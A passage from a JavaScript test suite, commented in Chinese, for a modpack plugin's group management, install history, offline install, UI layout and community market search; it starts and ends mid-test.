  assertEqual(raw.groupOrigins['分组二'].source, 'user', '重命名同步 groupOrigins')
  assertEqual(Object.keys(raw.groupOrigins).join(','), '分组二', '删掉旧组 origin')
  const removed = mutateMarketGroups(profile, { action: 'delete', name: '新组' }, options)
  assert(removed.ok, '删除分组成功')
  assertEqual(removed.groupOrder.join(','), '分组二')
  assert(mutateMarketGroups(profile, { action: 'delete', name: '分组二' }, options).ok, '删除最后一个分组成功')
  assert(!mutateMarketGroups(profile, { action: 'delete', name: '分组二' }, options).ok, '重复删除拒绝')
  const afterDelete = JSON.parse(fs.readFileSync(stateFile, 'utf8'))
  assertEqual(Object.keys(afterDelete.groups).length, 0, '删除分组后 groups 里无残留')
})

test('分组管理：插件管理界面与后端路由都在，写操作优先走市场接口', () => {
  const client = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  const host = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  assert(client.includes('分组管理'), '插件管理要有分组管理入口')
  assert(client.includes('/dsh-market/groups'), '分组改动优先走插件市场自己的接口')
  assert(client.includes('/plugins/groups'), '市场接口不可用时回退到整合包自己的接口')
  assert(host.includes("route('/dsh-modpack-kit/api/plugins/groups'"), '后端要有分组写接口')
  assert(host.includes('mutateMarketGroups'), '后端直接改分组要遵循市场规则')
  assert(client.includes('groupMgr'), '分组弹窗状态存在')
})

test('选插件界面：分组头不再算兼容，明细代码一并清掉', () => {
  const client = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  const host = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  // 服务端不再给分组算兼容
  assert(!host.includes('findings: result.findings'), 'index.js 不该再往分组里塞兼容明细')
  assert(!host.includes('compat = { level:'), 'index.js 不该再算分组兼容结论')
  assert(host.includes('groups = views.groups.map((group) => ({ name: group.name, members: group.members, missing: group.missing }))'), '分组只留成员与缺失成员')
  // 客户端不留标记、明细块、滚动逻辑
  for (const mark of ['compatOpen', 'openCompat', 'compatRefs', 'compatColor', 'compatText', '兼容：']) {
    assert(!client.includes(mark), 'client.js 不该再留 ' + mark)
  }
  // 装之前的兼容列表仍在（那是真正有用的提示）
  assert(client.includes('function CompatList(props)'), '打包/安装结果里的兼容列表要保留')
  assert(host.includes('compat: compatFor(inspected.manifest)'), 'inspect 的兼容检查要保留')
})

test('显示名：侧栏、设置、插件页与页面标题都叫「整合包工坊」', () => {
  const source = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  const labels = source.match(/label: \(\) => "[^"]+"/g) || []
  const pluginLabels = labels.filter((line) => line.includes('整合包'))
  // 设置页、侧栏、插件页三个挂载位；settings.plugins.tab 在新宿主已移除，不再注册
  assertEqual(pluginLabels.length, 3)
  for (const line of pluginLabels) assertEqual(line, 'label: () => "整合包工坊"')
  assert(!source.includes('整合包modpack-kit'), '不该再留着「整合包modpack-kit」')
  assert(source.includes('fontWeight: 600 } }, "整合包工坊")'), '页面标题也应是「整合包工坊」')
  const zh = JSON.parse(fs.readFileSync(new URL('../locale/zh.json', import.meta.url), 'utf8'))
  assertEqual(zh.meta.title, '整合包工坊')
})

test('启动时就补挂槽位：自己拉状态并重试几次，别等用户先去看设置', () => {
  const source = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(source.includes('const refreshPlacement = async (left) => {'), '应自己拉一次 /status 拿开关')
  assert(source.includes('refreshPlacement(3)'), '启动时拉一次、失败再退避重试')
  assert(source.includes('[900, 2600, 6000, 11000]'), '前十秒补看几次，晚声明的槽位也能挂上')
  assert(source.includes('for (const timer of timers) clearTimeout(timer)'), '卸载时要清掉定时器')
})

test('选插件界面：分组可折叠、可一键加入', () => {
  const source = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  for (const mark of ['const sections = useMemo', 'const renderList = () =>', '一键加入', '清空本组', 'folded[section.name]', 'renderOne(entry)']) {
    assert(source.includes(mark), 'client.js 应包含 ' + mark)
  }
  const host = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  assert(host.includes("from './lib/groups.mjs'"), 'index.js 应导入 groups 模块')
  assert(host.includes('groupViews('), 'index.js 应用 groupViews')
  assert(host.includes('groupSource = market.present'), 'index.js 应记录分组来源')
})

test('最近记录：能按时间删一条，也能整体清空', () => {
  const home = tmpDir('history-home')
  const before = process.env.DSH_HOME
  process.env.DSH_HOME = home
  try {
    appendHistory({ kind: 'pack', name: 'a' })
    appendHistory({ kind: 'install', name: 'b' })
    const list = readHistory()
    assertEqual(list.length, 2, '应有两条记录')
    assertEqual(list[0].name, 'b', '新的记在前面')
    const newest = list[0].at
    const left = removeHistory(newest)
    assertEqual(left.length, 1, '删掉一条后剩一条')
    assertEqual(left[0].name, 'a', '留下的是另一条')
    assertEqual(readHistory().length, 1, '删除要落盘')
    const empty = clearHistory()
    assertEqual(empty.length, 0, '清空返回空列表')
    assertEqual(readHistory().length, 0, '清空要落盘')
  } finally {
    if (before === undefined) delete process.env.DSH_HOME
    else process.env.DSH_HOME = before
  }
})

test('安装导入页：安全检测与兼容性整块可折叠，最近记录可折叠可删', () => {
  const source = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  for (const mark of [
    'function FoldBox(props)',
    'title: "安全检测"',
    'title: "兼容性"',
    'title: "最近记录"',
    '清空记录',
    '清空最近记录',
    'props.actions',
    'dropHistory(item, false)',
    '离线安装（不联网，直接用包里自带的）',
  ]) {
    assert(source.includes(mark), 'client.js 应包含 ' + mark)
  }
  // 两块报告都改成 FoldBox（不再各画一行标题 + 单独按钮）
  assert(/h\(FoldBox, \{\s*title: "安全检测"/u.test(source), 'ScanReport 应走 FoldBox')
  assert(/h\(FoldBox, \{\s*title: "兼容性"/u.test(source), 'CompatList 应走 FoldBox')
  assert(!source.includes('toggleOpen'), '旧的单独展开按钮应已移除')
  const host = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  assert(host.includes("'/dsh-modpack-kit/api/history/clear'"), 'index.js 应有清空记录路由')
  assert(host.includes("'/dsh-modpack-kit/api/history/remove'"), 'index.js 应有删除单条路由')
  assert(host.includes('probeRegistry: () => probeRegistry(config)'), 'index.js 应把探测交给 installPack')
})

test('离线安装：探不到 registry 就用包里自带的那份', () => {
  const inst = fs.readFileSync(new URL('../lib/install.mjs', import.meta.url), 'utf8')
  for (const mark of [
    "let offline = options.offline === true",
    'offline = !(await context.probeRegistry())',
    'const fromMarketSource = !offline &&',
    'if (!offline && !marketHit && (options.preferMarket !== false || fromMarketSource)',
    '当前没网：这个包只记版本、没带本体，装不了',
  ]) {
    assert(inst.includes(mark), 'install.mjs 应包含 ' + mark)
  }
  const stub = fs.readFileSync(new URL('../assets/install-stub.mjs', import.meta.url), 'utf8')
  assert(stub.includes("const offline = has('--offline')"), '安装器要认 --offline')
  assert(stub.includes('--offline         不联网'), '用法里要写清 --offline')
  assert(stub.includes("const fromMarket = !offline &&"), '离线时不先问市场')
  const reg = fs.readFileSync(new URL('../lib/registry.mjs', import.meta.url), 'utf8')
  assert(reg.includes('export async function probeRegistry'), 'registry 应导出 probeRegistry')
  assert(reg.includes("'/-/ping'"), '探测应打 /-/ping')
})

test('版本来源：按整合包实际带没带本体禁用不可用选项并灰显', () => {
  const source = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  for (const mark of [
    'const packEmbedded = packPlugins.filter((p) => p.embedded === true',
    'pack: packEmbedded > 0',
    'offline: packEmbedded === packTotal',
    '轻量包只记版本、不带插件本体，没有包内版本可用',
    '轻量包只记版本、不带插件本体，必须联网安装',
    '个插件不带本体，离线装不全；要完全离线请用完整包',
    'opacity: 0.45',
    'filter: "grayscale(1)"',
    'cursor: "not-allowed"',
    'disabled,',
    '灰色选项不可用：',
  ]) {
    assert(source.includes(mark), 'client.js 应包含 ' + mark)
  }
  assert(/const disabled = !sourceAvailable\[opt\.value\]/u.test(source), '不可用的来源选项要禁用')
  assert(/if \(!disabled\) setSourceMode\(opt\.value\)/u.test(source), '禁用项点击不应改选项')
  assert(/sourceMode === "offline" && !sourceAvailable\.offline/u.test(source), '换了包类型后要收回不可用的离线来源')
})

test('附属小插件清单：设置页里默认折叠，可展开与收起', () => {
  const source = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  for (const mark of [
    'function SubpluginList(props)',
    'title: "附属小插件清单"',
    'defaultOpen: false',
    'hint: "展开（" + subs.length + " 个）"',
    'collapsedNote: "有 " + subs.length + " 个附属小插件',
  ]) {
    assert(source.includes(mark), 'client.js 应包含 ' + mark)
  }
  assert(/function SubpluginList[\s\S]*?return h\(FoldBox, \{/u.test(source), 'SubpluginList 应走 FoldBox 折叠容器')
  assert(!source.includes('在这里显示附属小插件清单'), '设置页不再提供「在这里显示附属小插件清单」开关')
  assert(!source.includes('cfg.showSubplugins'), '附属小插件清单不再受 showSubplugins 开关控制')
})

test('请求体解析只有一处：路由统一用 readJsonBody，别再手写 asJson(await readBody(req))', () => {
  const text = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  assert(text.includes('readJsonBody'), 'index.js 要引入统一助手')
  assert(!/\basJson\(/.test(text), 'index.js 里不该再手写 asJson(…)：容易漏 await 或忘给默认值')
  const http = fs.readFileSync(new URL('../lib/http.mjs', import.meta.url), 'utf8')
  assert(http.includes('export const readJsonBody = async (req, fallback = {}, limit = MAX_JSON_BODY) =>'), '助手要能带体积上限（drop 路由用 256 MB）')
})

test('轻量包取不到版本时要给出替代方案（不是干巴巴报错）', () => {
  const src = fs.readFileSync(new URL('../lib/install.mjs', import.meta.url), 'utf8')
  assert(src.includes('轻量包只记版本号，市场上没有这个版本时就装不回来'), '要解释为什么装不回来')
  assert(src.includes('完整包或混合包'), '要给出可操作的替代方案')
  assert(src.includes('元数据缺少') && src.includes('没有版本信息'), 'registry 侧「没有这个版本」的几种说法也要算进这一类')
})
test('AI 搜索：借用插件市场新接口，旧版市场自动退回关键词', () => {
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(cli.includes('"/dsh-market/ai-search"'), '要走插件市场的 AI 搜索接口，而不是自己再实现一遍模型调用')
  assert(cli.includes('function marketAiSearchReady()'), '先探一次路由，旧版市场没有这条就不要显示开关')
  assert(cli.includes('function readAiSearchPref()') && cli.includes('dsh-modpack-kit:ai-search'), '开关状态存本地，刷新后还在')
  assert(cli.includes('credentials: "same-origin"'), '同源请求要带上鉴权 cookie，否则宿主会 401')
  assert(cli.includes('AI 搜索：开') && cli.includes('AI 来找'), '界面上要有开关与触发按钮')
  assert(cli.includes('当前装的插件市场没有 AI 搜索'), '旧版/没装时要说明为什么没有开关')
  assert(cli.includes('AI 搜索的 token 消耗记在插件市场那边'), '要写明 token 扣在市场那边，不是本插件')
  assert(cli.includes('e.key === "Enter"'), '回车触发 AI 搜索')
  const idx = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  assert(idx.includes('const searchCache = new Map()'), '关键词搜索要有短缓存，翻页/切分类不必重算')
  assert(idx.includes('searchCache.get(cacheKey)') && idx.includes('searchCache.size > 40'), '缓存要有命中与容量上限')
})

test('插件市场：设置里能强制关掉它在侧栏里的那一行，悬浮写明理由', () => {
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  const store = fs.readFileSync(new URL('../lib/store.mjs', import.meta.url), 'utf8')
  assert(store.includes('forceHideMarketSidebar: false'), '设置项要有默认值，默认不关别人家的东西')
  assert(cli.includes('const MARKET_SIDEBAR_ROUTE = "/dsh-market/sidebar-entry"'), '要写插件市场自己的侧栏入口接口')
  assert(cli.includes('body: JSON.stringify({ enabled: enabled === true })'), '写的是市场的 enabled，不是我们的设置')
  assert(cli.includes('强制关闭侧栏里的插件市场显示'), '设置里要有这个开关')
  assert(cli.includes('每次开机强制显示还关不掉很烦吧'), '悬浮要写主人指定的那句话')
  assert(cli.includes('forceHideMarketSidebar === true'), '开机要按设置再确认一次')
  assert(cli.includes('只关市场自己的，不动整合包'), '开关文案要写明关的是市场自己那一行')
  assert(cli.includes('与上面整合包的入口无关'), '要标明这个开关和上面的整合包入口无关')
  assert(cli.includes('不动整合包的入口'), '要说明整合包的三处显示位不受影响')
  assert(!/toggleMarketSidebar[\s\S]{0,600}savePlacement/u.test(cli), '这个开关不许顺手改整合包自己的显示位')
  assert(cli.includes('enforceMarketSidebarOff'), '插件加载时就要关一次，不必等用户点开某一栏')
  assert(cli.includes('data.config.forceHideMarketSidebar === true'), '开机确认要读服务端配置，不能只信界面状态')
})

test('标签行：刷新按钮和「设置与记录」同一行、排在最右边', () => {
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(cli.includes('await load(3)'), 'Page 要把重新读状态的能力传下去')
  assert(!cli.includes('envLine, refreshNote ? h("span"'), '刷新的结果说明不许插进标签行，避免把刷新按钮挤到下一行')
  assert(!cli.includes('refreshMsg ? h("span"'), '刷新失败原因不许插进标签行，避免把刷新按钮挤到下一行')
  assert(cli.includes('whiteSpace: "nowrap", flexShrink: 0, minWidth: "54px"'), '刷新按钮要固定宽度且不换行')
  assert(cli.includes('}, "刷新")'), '刷新按钮文案保持固定，不因刷新中/成功而改变宽度')
  assert(cli.includes('const refreshToast = (refreshNote || refreshMsg)') && cli.includes('transform: "translateX(-50%)"'), '刷新结果要改用固定定位浮层提示')
  assert(cli.includes('refreshBtn)'), '刷新按钮要排在标签行末尾')
  assert(cli.includes('· 正在刷新…'), '刷新中要有反馈（写在按钮标题提示里）')
  assert(cli.includes('重新读一遍插件列表、市场目录与进度窗'), '悬浮要说明刷新做了什么')
  assert(cli.includes('setGen((n) => n + 1)'), '刷新后要让面板重挂，否则看起来像没反应')
  assert(cli.includes('key: "pack-" + gen'), '面板要用 gen 当 key')
  assert(cli.includes('刷新失败：'), '刷新失败要给出原因')
  // 刷新只管整合包自己：不调别的插件（「解除卡顿」有自己的按钮）。
  const refreshBlock = cli.slice(cli.indexOf('const doRefresh = async () => {'), cli.indexOf('const gen = props.gen'))
  assert(!refreshBlock.includes('pressUnlag'), '刷新不许去调解除卡顿')
  assert(!refreshBlock.includes('dsh-unlag'), '刷新里不该出现别的插件的接口')
  assert(refreshBlock.includes('props.onRefresh'), '刷新要重读整合包自己的状态')
  assert(cli.includes('已重新读取整合包自己的状态'), '刷完要说明只刷了自己')
  assert(cli.includes('只刷新整合包自己'), '悬浮要写明只刷新整合包自己')
})

test('进度窗：位置按像素夹边，拖动不再自动判定，展开高度固定', () => {
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  // 只保留「夹回可见区」这一件事：自动判定向上/向下、自动算高度，全部下线
  assert(cli.includes('function clampDockPos(pos, viewport, size)'), '位置只做夹边')
  assert(cli.includes('function dockFromFractions(saved, viewport)'), '换窗口时按相对坐标还原一次')
  assert(!cli.includes('dockFrame'), '不该再有任何「一帧预算布局」的家伙')
  assert(!cli.includes('column-reverse'), '不该再有向上展开')
  assert(!cli.includes('sizeOpen') && !cli.includes('sizeClosed'), '不该再记两套尺寸')
  assert(cli.includes('const DOCK_W = 300'), '宽度固定，不再按视口收窄')
  assert(cli.includes('const DOCK_OPEN_MAX_H = 420'), '展开高度固定上限，交给窗内滚动')
  assert(cli.includes('width: DOCK_W + "px"'), '宽度是常数')
  assert(cli.includes('const DOCK_HEAD_H = 44'), '夹边只按标题行高度算')
  assert(cli.includes('const placed = clampDockPos(pos, vp, { w: DOCK_W, h: DOCK_HEAD_H })'), '展开不会把窗口顶上去')
  assert(cli.includes('const openMaxH = Math.max(160, Math.min(DOCK_OPEN_MAX_H, vp.height - placed.y - DOCK_MARGIN))'), '展开高度按「当前位置往下还剩多少」缩，位置不动')
  assert(cli.includes('maxHeight: open ? openMaxH + "px" : "none"'), '展开用算出来的可用高度')
  assert(!cli.includes('const [size, setSize]'), '不再量尺寸（量了就会跟钳位互相打架）')
  assert(cli.includes('const placed = clampDockPos(pos, vp, { w: DOCK_W, h: DOCK_HEAD_H })') || cli.includes('const placed = clampDockPos(pos, viewportSize(), size)'), '渲染只夹边')
  assert(cli.includes('const [pos, setPos] = useState(() => dockFromFractions(readDockPos(), viewportSize()))'), '界面里的位置是像素')
  assert(cli.includes('const next = clampDockPos({ x: event.clientX - drag.dx, y: event.clientY - drag.dy }, vp, size)'), '拖动只用指针位移 + 起手尺寸')
  assert(!cli.includes('pos.fx * vp.width'), '拖动/渲染都不该再从相对坐标反推像素')
  assert(cli.includes('const pillAt = clampDockPos(pos, vp, { w: pillW, h: pillH })'), '胶囊也走同一套夹边')

  // 召回回调里调用的每个函数都必须真有定义，否则一按就 ReferenceError、整块面板被吞成空白
  const recallStart = cli.indexOf('subscribeDockReset(() => {')
  const recallEnd = recallStart < 0 ? -1 : cli.indexOf('}), [])', recallStart)
  assert(recallStart > 0 && recallEnd > recallStart, '召回回调应该在')
  const recallBody = cli.slice(recallStart, recallEnd)
  const called = [...recallBody.matchAll(/([A-Za-z_$][\w$]*)\s*\(/g)].map((m) => m[1])
  const missing = called.filter((name) => !name.startsWith('set') && !['if', 'for', 'function'].includes(name) && !cli.includes('function ' + name + '('))
  assert(missing.length === 0, '召回回调里调用了没定义的函数：' + missing.join('、'))

  // 纯函数：四种窗口 × 各种摆放，全都得落在可见区里
  const geoStart = cli.indexOf('const DOCK_TOP_INSET = 56')
  const geoEnd = cli.indexOf('// 召回：标签行那个显眼按钮')
  assert(geoStart > 0 && geoEnd > geoStart, '几何函数要能单独取出来测')
  const geo = new Function(cli.slice(geoStart, geoEnd) + '\nreturn { clampDockPos, dockFromFractions, DOCK_W, DOCK_OPEN_MAX_H, DOCK_TOP_INSET, DOCK_MARGIN };')()
  const { clampDockPos, dockFromFractions, DOCK_W, DOCK_TOP_INSET } = geo
  const viewports = [[1920, 1080], [1280, 800], [800, 600], [420, 520]]
  for (const [vw, vh] of viewports) {
    const viewport = { width: vw, height: vh }
    const openSize = { w: DOCK_W, h: 420 }
    // 没有位置时落右下角
    const fallback = clampDockPos(null, viewport, { w: DOCK_W, h: 44 })
    assert(fallback.x === vw - DOCK_W - 12 && fallback.y === vh - 44 - 12, vw + 'x' + vh + ' 默认位置该在右下角：' + JSON.stringify(fallback))
    for (const pos of [{ x: -999, y: -999 }, { x: 99999, y: 99999 }, { x: 40, y: 40 }, { x: vw / 2, y: vh / 2 }]) {
      for (const size of [{ w: DOCK_W, h: 44 }, openSize]) {
        const at = clampDockPos(pos, viewport, size)
        assert(at.x >= 4 && at.x <= Math.max(4, vw - size.w - 4), '横向出界了：' + vw + 'x' + vh + ' ' + JSON.stringify(pos) + ' -> ' + JSON.stringify(at))
        assert(at.y >= DOCK_TOP_INSET && at.y <= Math.max(DOCK_TOP_INSET, vh - size.h - 4), '纵向出界了：' + vw + 'x' + vh + ' ' + JSON.stringify(pos) + ' -> ' + JSON.stringify(at))
      }
    }
    // 同一相对坐标在更大视口里要跟着往外走
    const small = dockFromFractions({ fx: 0.5, fy: 0.5 }, { width: 800, height: 600 })
    const big = dockFromFractions({ fx: 0.5, fy: 0.5 }, { width: 1600, height: 1000 })
    assert(small.x === 400 && small.y === 300 && big.x === 800 && big.y === 500, '相对坐标要按比例还原')
  }
})
test('解除卡顿：本机装了 dsh-unlag 才出按钮，悬浮写明来源', () => {
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(cli.includes('const UNLAG_STATE_ROUTE = "/dsh-unlag/state"'), '检测要用它自己的 state 接口')
  assert(cli.includes('"x-dsh-unlag": "1"'), '按下要带它要求的头，否则 403')
  assert(cli.includes('/dsh-unlag/reload?requestId='), '按钮就是让它整理一次')
  assert(cli.includes('来自插件市场的 dsh-unlag@'), '悬浮要写明来源与版本，别让人以为是本插件功能')
  assert(cli.includes('typeof data.version === "string"'), '读不到版本就当没装，别硬塞按钮')
})

test('整合包市场：目录形状、检索、分类与分页都在服务端算', () => {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'dsh-modpack-market-'))
  const previous = process.env.DSH_HOME
  process.env.DSH_HOME = home
  try {
    const config = { ...DEFAULT_CONFIG }
    const dir = path.join(home, 'dsh-modpack', 'modpack-market')
    fs.mkdirSync(dir, { recursive: true })
    const pack = (id, name, category, extra) => ({
      id, name, author: 'tester', category, version: '1.0.0', strategy: 'lite',
      file: id + '-lite.dshpack', sha256: 'a'.repeat(64), size: 2048, createdAt: '2026-11-27',
      description: { zh: name + ' 的说明', en: '' }, plugins: [{ name: 'demo-' + id, version: '1.0.0' }], downloads: 10,
      ...extra,
    })
    const data = {
      schema: 1,
      builtAt: '2026-11-27T00:00:00Z',
      count: 3,
      categories: [{ id: 'util', label: '实用功能', count: 2 }, { id: 'ui', label: '界面美化', count: 1 }],
      packs: [pack('a-pack', '甲包', '实用功能'), pack('b-pack', '乙包', '实用功能'), pack('c-pack', '丙包', '界面美化')],
    }
    fs.writeFileSync(path.join(dir, 'packs.cache.json'), JSON.stringify({
      fetchedAt: Date.now(),
      source: 'https://example.com/packs.json',
      sourceBase: 'https://example.com/market',
      data,
    }), 'utf8')

    const summary = marketSummary(config)
    assert(summary.present === true && summary.count === 3, '缓存写得对就该读得出 3 个')
    assert(summary.stale === false, '刚写进去的不该算过期')

    const all = searchMarket(config, { page: 1, pageSize: 2, installed: ['demo-a-pack'] })
    assert(all.ok === true && all.total === 3 && all.items.length === 2 && all.hasMore === true, '一页 2 条、还有下一页')
    assert(all.items[0].installed.all === true, '已装的排前面，并且标出来')
    assert(/\/market\/packs\/a-pack-lite\.dshpack$/u.test(all.items[0].url), '包地址要用缓存的 sourceBase 拼')

    const page2 = searchMarket(config, { page: 2, pageSize: 2 })
    assert(page2.items.length === 1 && page2.hasMore === false, '第二页只剩 1 条')

    const byCategory = searchMarket(config, { category: '界面美化', page: 1, pageSize: 10 })
    assert(byCategory.total === 1 && byCategory.items[0].id === 'c-pack', '分类要能用中文标签筛')

    const byQuery = searchMarket(config, { query: '乙包', page: 1, pageSize: 10 })
    assert(byQuery.total === 1 && byQuery.items[0].id === 'b-pack', '按名字搜得到')

    const byPlugin = searchMarket(config, { query: 'demo-c-pack', page: 1, pageSize: 10 })
    assert(byPlugin.total === 1 && byPlugin.items[0].id === 'c-pack', '按包内插件名也搜得到')

    const found = findMarketPack(config, 'b-pack')
    assert(found.ok === true && found.pack.id === 'b-pack', '按 id 找条目')
    assert(findMarketPack(config, 'nope').ok === false, '没有的 id 要明说没有')
  } finally {
    if (previous === undefined) delete process.env.DSH_HOME
    else process.env.DSH_HOME = previous
    fs.rmSync(home, { recursive: true, force: true })
  }
})

test('整合包市场：页面入口、下载交接、附属开关与规则页都在', () => {
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(cli.includes('function MarketPanel(props)'), '要有独立的整合包市场面板')
  assert(cli.includes('["market", "社区资源"]'), '标签行要多一栏「社区资源」')
  assert(cli.includes('showModpackMarket !== false'), '设置里关掉就不显示那一栏')
  // 关掉后标签要立刻消失，来回切设置也不能又亮着（以前会读打开页面那一次的旧状态）
  assert(cli.includes('const marketVis = { value: true, subs: new Set() }'), '要有模块级的可见性状态')
  assert(/const \[marketOn, setMarketOn\] = useState\(\(\) => readMarketVisible\(\)\)/u.test(cli), 'Home 要订阅可见性')
  assert(cli.includes('...(marketOn ? [["market", "社区资源"]] : [])'), '标签行按可见性渲染')
  assert(cli.includes('setMarketVisible(data.config.showModpackMarket !== false)'), '保存后立刻同步可见性')
  assert(/const \[cfg, setCfg\] = useState\(\(\) => \(\{ \.\.\.\(\(props\.status && props\.status\.config\) \|\| \{\}\), \.\.\.\(liveCfg\.value \|\| \{\}\) \}\)\)/u.test(cli), '设置页重新挂载要并上最近一次配置')
  assert(cli.includes('const installRequest = { value: null, subs: new Set() }'), '市场到安装页只交接一次')
  assert(cli.includes('requestInstall({ token: data.token, fileName: data.fileName, packName: pack.name })'), '下载完把 token 递过去')
  assert(cli.includes('api("/inspect", { token: payload.token })'), '安装页接到之后仍走原来的识别')
  assert(cli.includes('上传方式与规则'), '规则要有独立页面')
  assert(cli.includes('只收两种包：轻量包（lite'), '规则里要写明收轻量包与混合包')
  assert(cli.includes('清单里的 customization 是必填项'), '规则里要写明 customization 必填与两个词条')
  assert(cli.includes('轻量包写 none（词条「无修改」）'), '轻量包要对应「无修改」')
  assert(cli.includes('混合包写 custom（词条「有自定义」）'), '混合包要对应「有自定义」')
  assert(cli.includes('条目里不要写介绍、名称、作者、插件清单'), '规则要写明介绍取自包内 dsh-modpack.json，不写在条目里')
  assert(!cli.includes('"name": "B站三件套"'), '清单示例不该再示范在条目里写 name/description，避免两套说法')
  assert(cli.includes('下载码'), '详情页要有下载码（直链 + sha256）')
  assert(cli.includes('这个整合包是做什么的'), '详情里要有整合包介绍')
  assert(cli.includes('包含的插件（这些插件会干什么）'), '要列出包内插件与用途')
  assert(cli.includes('MarketPanel, { key: "market-" + gen'), '市场面板也要跟着刷新重挂')
  assert(cli.includes('还没有整合包目录'), '接口没就绪时要给一句人话，而不是只丢 HTTP 代号')
  assert(cli.includes('重启一次 DSH 后生效'), '404/405 要提示重启宿主')
  assert(cli.includes('这个接口在当前运行的 DSH 里还没加载'), '旧宿主上的 405 要说清原因')
  assert(cli.includes('这个类型下还没有整合包'), '目录为空时要显示空态')
  assert(cli.includes('没有匹配的整合包'), '搜不到要有空态与清空按钮')
  assert(cli.includes('function ModpackBrowser(props)'), '整包浏览要独立成一层，外面再包左侧大类')
  assert(cli.includes('railBtn("modpack", "整合包"') && cli.includes('railBtn("plugin", "插件"'), '左侧要有「整合包」「插件」两个大类')
  assert(cli.includes('请先安装插件市场'), '没装插件市场时「插件」这一类要提示去装，而不是给空列表')
  assert(cli.includes('「插件」这一类直接读插件市场（dshmarket）的目录与检索'), '插件分类要说明功能基于插件市场')
  assert(cli.includes('api("/catalog/search", { query, category, sort, page: 1, pageSize: 20 })'), '插件分类复用市场目录的检索接口')
  assert(cli.includes('function CategoryChips(props)'), '分类胶囊要抽成两处共用的一份')
  assert(cli.includes('h(CategoryChips, { chips, value: category, onChange: setCategory })'), '插件分类要用与打包页同一套胶囊')
  assert(cli.includes('h(CategoryChips, { chips, value: category, onChange: setCategory })') && cli.includes('跟打包页同一套：分类、搜索、已装优先'), '插件分类的检索口径要跟打包页一致')
  assert(cli.includes('tab === "market" ? null :'), '打包/安装的安全说明不该出现在社区资源里')
  assert(cli.includes('const retry = () =>'), '加载失败要能重试')
  assert(cli.includes('[reloadKey]'), '重试要靠 reloadKey 重新拉一次')
  assert(cli.includes('搜索整合包'), '搜索面板照 PCL 的标题')
  assert(cli.includes('重置条件') && cli.includes('安装已有整合包'), 'PCL 右下三个按钮里能做的两个要有')
  assert(!cli.includes('"来源"'), 'PCL 的「来源」筛选我们没有：不摆出来')
  assert(cli.includes('const renderRow = (pack) => {'), '列表改成 PCL 那种一行一个的行式布局')
  const index = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  assert(index.includes("communityRoute('/dsh-modpack-kit/api/market'"), '要有目录接口')
  assert(index.includes("communityRoute('/dsh-modpack-kit/api/market/search'"), '检索走服务端')
  assert(index.includes("communityRoute('/dsh-modpack-kit/api/market/download'"), '下载走服务端并换 token')
  assert(index.includes('createHash(\'sha256\').update(bytes).digest(\'hex\')'), '下载后要核对 sha256')
  assert(index.includes('pack.size > 0 && bytes.length !== pack.size'), '体积对不上也要拦')
  const community = fs.readFileSync(new URL('../lib/community.mjs', import.meta.url), 'utf8')
  assert(community.includes('const enabled = config.showModpackMarket !== false'), '开关在 community 那层：关掉整层下线')
  assert(index.includes('ensureMarket(false)'), '进插件时补一次目录（一次启动只补一次）')
  const store = fs.readFileSync(new URL('../lib/store.mjs', import.meta.url), 'utf8')
  assert(/showModpackMarket: true/u.test(store), '默认开启')
  assert(/catalogRefreshHours: 24/u.test(store), '默认一天一轮询')
  assert(!/modpackRefreshHours/u.test(store), '旧的整合包刷新小时已并入 catalogRefreshHours')
  assert(!/showSubplugins/u.test(store), '附属小插件不再留无用的总开关配置')
  assert(!/showAnnotate/u.test(store), '代码标注已移出附属小插件，不再留 showAnnotate 配置')
  const modpackCatalog = fs.readFileSync(new URL('../lib/modpack-catalog.mjs', import.meta.url), 'utf8')
  assert(modpackCatalog.includes('config.catalogRefreshHours'), '整合包目录摘要的刷新周期要跟 catalogRefreshHours 走')
  assert(index.includes('config.catalogRefreshHours') && index.includes('body.force === true'), '整合包目录自动同步与强制同步要统一读 catalogRefreshHours')
  assert(!index.includes('config.modpackRefreshHours'), '后端不应再读已移除的 modpackRefreshHours')
})

test('curl 兜底要保留原始字节（中文 JSON 不能被重新编码）', () => {
  const body = Buffer.from(JSON.stringify({ name: '效率三件套', note: '中文与 emoji 🚀' }), 'utf8')
  const raw = Buffer.concat([Buffer.from('HTTP/1.1 200 OK\r\ncontent-type: application/json\r\n\r\n', 'latin1'), body])
  const parsed = parseCurlResponse(raw)
  assert(parsed.status === 200, '状态码要读出来')
  assert(parsed.body.equals(body), '正文必须逐字节一致，不能按 utf8 解码再 latin1 回写')
  const json = JSON.parse(parsed.body.toString('utf8'))
  assert(json.name === '效率三件套' && json.note.includes('🚀'), '解析回来中文与 emoji 不能坏')
  const src = fs.readFileSync(new URL('../lib/net.mjs', import.meta.url), 'utf8')
  assert(src.includes("encoding: 'buffer'"), 'execFile 必须拿 Buffer，而不是先解成字符串')
  assert(!src.includes("Buffer.from(stdout, 'latin1')"), '不要再用 latin1 把字符串转回 Buffer')
})

test('分组重名：不同包用同一个组名时，后来者加数字后缀，同一个包再装不重复建组', () => {
  const profile = tmpDir('group-rename')
  fs.mkdirSync(path.join(profile, '.dsh-market'), { recursive: true })
